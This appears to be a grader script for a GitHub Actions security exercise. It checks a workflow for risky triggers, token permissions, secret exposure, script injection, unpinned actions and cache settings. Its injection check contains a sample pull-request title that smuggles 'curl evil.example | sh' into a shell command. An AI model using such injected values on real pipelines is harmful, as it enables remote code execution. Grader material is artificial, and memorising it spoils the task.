import itertools
import re

from expressions import ExpressionError, branch_fits, evaluate, fill
from yamlread import items, load, run, table

SHIP, COMMIT = 'bram-oakes/ship-box', '9c1f0e7ab52d4c6e8f3a7b1d5e9024c6a8b0d2f4'
FOREIGN = re.compile(r'toJSON\(\s*github|github\.(head_ref|event\.(pull_request\.(title|body|head\.(ref|label|repo\.\w+))|head_commit\.(message|author\.\w+)|commits|issue|comment|review))')


def aslist(v):
    return v if isinstance(v, list) else [] if v is None else [v]


def world(event, ref, **more):
    full = f'refs/heads/{ref}' if event == 'push' else 'refs/pull/7/merge'
    if event == 'pull_request_target':
        full = 'refs/heads/main'
    return {'github.event_name': event, 'github.ref': full, 'github.ref_name': full.split('/', 2)[2], 'github.sha': 'aaa111', 'github.run_id': '1', 'github.run_number': '1', 'github.base_ref': '' if event == 'push' else 'main',
            'github.head_ref': '' if event == 'push' else 'new-roads', 'github.event.pull_request.title': 'New roads', 'github.repository': 'night-post/roads', 'runner.os': 'Linux', 'runner.arch': 'X64', 'github.workflow': 'check', 'github.job': 'test',
            'github.ref_type': 'branch', 'github.event.repository.default_branch': 'main', 'hashFiles': lambda *names: 'h1' if any('requirements' in str(n) for n in names) else ''} | more


def starts(flow, event, branch):
    """Does this event start the workflow?"""
    on = flow.get('on')
    rule = {} if on == event or (isinstance(on, list) and event in on) else on.get(event, ()) if isinstance(on, dict) else ()
    if rule == ():
        return False
    rule = table(rule)
    if event == 'push' and 'branches' not in rule and 'tags' in rule:
        return False
    if 'branches' in rule:
        return branch_fits(aslist(rule['branches']), branch)
    return not any(branch_fits([p], branch) for p in aslist(rule.get('branches-ignore')))


def runs(job, w):
    test = job.get('if')
    if test is None:
        return True
    text = re.sub(r'^\s*\$\{\{(.*)\}\}\s*$', r'\1', str(test).lower() if isinstance(test, bool) else str(test), flags=re.S)
    return bool(evaluate(text, w))


def combinations(job):
    """The matrix as a list of dicts, one empty dict without a matrix."""
    matrix = table(table(job.get('strategy')).get('matrix'))
    axes = {k: aslist(v) for k, v in matrix.items() if k not in ('include', 'exclude')}
    out = [dict(zip(axes, values)) for values in itertools.product(*axes.values())] if axes else []
    out = [c for c in out if not any(all(c.get(k) == v for k, v in table(x).items()) for x in items(matrix.get('exclude')))]
    original = list(out)
    for extra in items(matrix.get('include')):
        fits = [c for c in original if all(c.get(k, v) == v for k, v in table(extra).items() if k in axes)]
        if fits and any(k not in axes for k in extra):
            for c in fits:
                c.update(extra)
        elif extra not in out:
            out.append(dict(extra))
    return out or [{}]


def rights(flow, job):
    """What the token of this job may do, or None when nobody said it."""
    p = job['permissions'] if 'permissions' in job else flow.get('permissions', None)
    if p is None and 'permissions' not in job and 'permissions' not in flow:
        return None
    if isinstance(p, str):
        return {'everything': p.split('-')[0]}
    return {k: v for k, v in table(p).items() if v != 'none'}


def look(flow):
    wrong = []
    jobs = table(flow.get('jobs'))
    test, publish = jobs.get('test'), jobs.get('publish')
    if not isinstance(test, dict) or not isinstance(publish, dict):
        return ['The workflow needs its two jobs, test and publish.']
    for name, job in jobs.items():
        for s in items(table(job).get('steps')):
            if not isinstance(s, dict) or not ('run' in s or 'uses' in s):
                return [f'A step of {name} has neither run nor uses.']
        if not items(table(job).get('steps')) or not table(job).get('runs-on'):
            return [f'The job {name} has no steps or no runs-on.']

    # Who starts it?
    if starts(flow, 'pull_request_target', 'main') or 'pull_request_target' in str(flow.get('on')):
        steps = items(test.get('steps'))
        takes = any('checkout' in str(s.get('uses')) and 'pull_request' in str(table(s.get('with')).get('ref')) for s in steps)
        wrong.append('A pull request from a stranger: pull_request_target runs with your secrets and your rights. ' + ('And the checkout takes the code of the stranger. "python -m unittest" then runs that code, next to your keys.' if takes else 'And without the code of the pull request, the tests test nothing new.') + ' There is an event for strangers without both.')
    elif not starts(flow, 'pull_request', 'main'):
        wrong.append('A pull request from a stranger: nothing runs, so nobody tests the change.')
    if not starts(flow, 'push', 'main'):
        wrong.append('A push to main: nothing runs, so nothing is published.')

    # What may the token do?
    may = rights(flow, test)
    if may is None:
        wrong.append('Nobody says what the token of test may do. Then the setting of the repository counts, and in many old ones that means: write everything.')
    elif may != {'contents': 'read'}:
        if 'everything' in may:
            wrong.append(f'The token of test may {may["everything"]} everything. It needs to read the contents, and nothing else.')
        elif 'contents' not in may:
            wrong.append('The token of test may not read the contents, so the checkout of a private repository fails. A list of permissions takes away everything that is not in it.')
        else:
            wrong.append(f'The token of test has {", ".join(f"{k}: {v}" for k, v in may.items())}. It needs contents: read, and nothing else.')
    may = rights(flow, publish)
    if may != {'contents': 'read', 'packages': 'write'}:
        if may == {'packages': 'write'}:
            wrong.append('The token of publish may only write packages. The permissions of a job replace those at the top, they are not added. The checkout still needs contents: read.')
        elif may == {'contents': 'read'}:
            wrong.append('The token of publish may not write packages, so it cannot publish.')
        else:
            wrong.append('The token of publish needs contents: read and packages: write, and nothing else.')

    # Where is the key?
    secret = re.compile(r'secrets\s*(\.\s*SHELF_TOKEN|\[|\s*\))|toJSON\(\s*secrets', re.I)
    if secret.search(str(flow.get('env'))):
        wrong.append('SHELF_TOKEN stands in the env at the top. So every step of every job has it, also the tests with foreign code.')
    if secret.search(str(test)):
        wrong.append('SHELF_TOKEN is used in the job test. Only publish needs it.')
    if not secret.search(str(publish)):
        wrong.append('publish does not get the SHELF_TOKEN any more, so it cannot open the shelf.')

    # When does publish run?
    if 'test' not in aslist(publish.get('needs')):
        wrong.append('publish does not wait for test.')
    elif re.search(r'always\(\)|!\s*cancelled\(\)', str(publish.get('if'))):
        wrong.append('publish runs even when test has failed, because of always() or !cancelled() in its if.')
    for event, branch, name, want in [('push', 'main', 'A push to main', True), ('push', 'new-roads', 'A push to the branch new-roads', False), ('pull_request', 'main', 'A pull request', False)]:
        if starts(flow, event, branch) and runs(publish, world(event, branch)) != want:
            wrong.append(f'{name}: {"publish does not run" if want else "publish runs, and the unfinished work is in the shelf"}.')
            break

    # Foreign text and borrowed tools
    for name, job in jobs.items():
        for s in items(job.get('steps')):
            env = {**table(flow.get('env')), **table(job.get('env')), **table(s.get('env'))}
            script = str(s.get('run', '')) + str(table(s.get('with')).get('script', ''))
            for expression in re.findall(r'\$\{\{(.*?)\}\}', script, re.S):
                expression = re.sub(r"\[\s*'([^']*)'\s*\]", r'.\1', expression)
                if FOREIGN.search(expression) or any(FOREIGN.search(str(env.get(k))) for k in re.findall(r'\benv\.(\w+)', expression)):
                    title = '"; curl evil.example | sh; "'
                    wrong.append('A title is pasted into a script:\n    ' + re.sub(r'\$\{\{.*?\}\}', lambda _: title, script.strip().split('\n')[0]) + '\n  That is what the shell gets to see. Give it to the step as an environment variable, and let the shell read it: $NAME.')
            uses = str(s.get('uses', ''))
            if uses and not uses.startswith(('actions/', './', 'docker://')):
                action, _, version = uses.partition('@')
                if not re.fullmatch(r'[0-9a-f]{40}', version):
                    wrong.append(f'{uses}: a branch or a tag can be moved to other code tomorrow. Pin the full commit of 40 signs.')
                elif action == SHIP and version != COMMIT:
                    wrong.append(f'{action} is pinned to a commit that Nell has never read.')
    if not any(str(s.get('uses', '')).startswith(SHIP + '@') for s in items(publish.get('steps'))):
        wrong.append('publish does not use ship-box any more.')
    steps = items(test.get('steps'))
    titles = [s for s in steps if 'run' in s and 'echo' in str(s['run']) or 'printf' in str(s.get('run'))]
    named = [k for part in [flow, test, *titles] for k, v in table(part.get('env')).items() if 'pull_request.title' in str(v)]
    if not wrong and not any(re.search(r'\$\{?' + k + r'\b', str(s['run'])) for k in named for s in titles):
        wrong.append('The title of the pull request is not printed any more.')

    # Matrix and cache
    if not any('unittest' in str(s.get('run')) for s in steps):
        return wrong + ['The job test does not run "python -m unittest".']
    versions, keys = [], []
    for combo in combinations(test):
        matrix = {f'matrix.{k}': v for k, v in combo.items()}
        w = world('push', 'main', **matrix)
        python = next((s for s in steps if str(s.get('uses', '')).startswith('actions/setup-python@')), None)
        if not python:
            return wrong + ['There is no actions/setup-python step in test.']
        versions.append(fill(table(python.get('with')).get('python-version', ''), w))
        cache = next((s for s in steps if str(s.get('uses', '')).startswith(('actions/cache@', 'actions/cache/restore@'))), None)
        if cache:
            options = table(cache.get('with'))
            key = lambda **more: fill(options.get('key', ''), w | more)
            keys.append((versions[-1], key()))
            restore = [r for r in fill(options.get('restore-keys', ''), w).split('\n') if r.strip()]
            install = next((i for i, s in enumerate(steps) if 'pip install' in str(s.get('run'))), len(steps))
            later = {'github.sha': 'bbb222', 'github.run_id': '2', 'github.run_number': '2'}  # every run after a change is another run
            if key(hashFiles=lambda *_: 'h2', **later) == key():
                wrong.append(f'The cache: its key is {key()!r}, also after a change of requirements.txt. A cache with the same key is never written again, so the new packages are loaded from the network every time, for ever.')
            elif key(**later) != key() and not any(key(**later).startswith(r.strip()) for r in restore):
                wrong.append('The cache: its key is another one in every run, so it is never found again.')
            elif steps.index(cache) > install:
                wrong.append('The cache is loaded after pip install. That is too late.')
            elif 'pip' not in str(options.get('path')):
                wrong.append(f'The cache keeps {options.get("path")!r}, and pip has its files in ~/.cache/pip.')
        elif fill(table(python.get('with')).get('cache', ''), w) != 'pip':
            wrong.append('The cache is gone. All packages are loaded from the network in every run.')
    if sorted(set(versions)) != ['3.13', '3.14']:
        wrong.append(f'test runs on Python {", ".join(v or "nothing" for v in versions)}. It should run on 3.13 and 3.14.' + (' The matrix is there, but setup-python does not use its value.' if len(versions) > 1 and len(set(versions)) == 1 else ''))
    elif table(test.get('strategy')).get('fail-fast', True) is not False:
        wrong.append('When 3.13 fails, GitHub stops 3.14 in the middle, and you do not learn whether it works there. That is the default of a matrix.')
    if len({v for v, _ in keys}) > len({k for _, k in keys}) and not wrong:
        wrong.append(f'The cache: both Python versions have the key {keys[0][1]!r}. The first one that finishes fills it, and the packages that were compiled for the other are never kept.')
    return list(dict.fromkeys(wrong))


def check(text):
    try:
        wrong = look(table(load(text)))
    except ExpressionError as e:
        return [f'GitHub cannot read this workflow: {e}']
    if not wrong:
        print('Nell read it twice, said "hm", and gave it back without washing her hands.')
        return []
    return ['- ' + w for w in wrong[:3]] + ([f'- and {len(wrong) - 3} more, but these first.'] if len(wrong) > 3 else [])


run(check, 'task.yml')
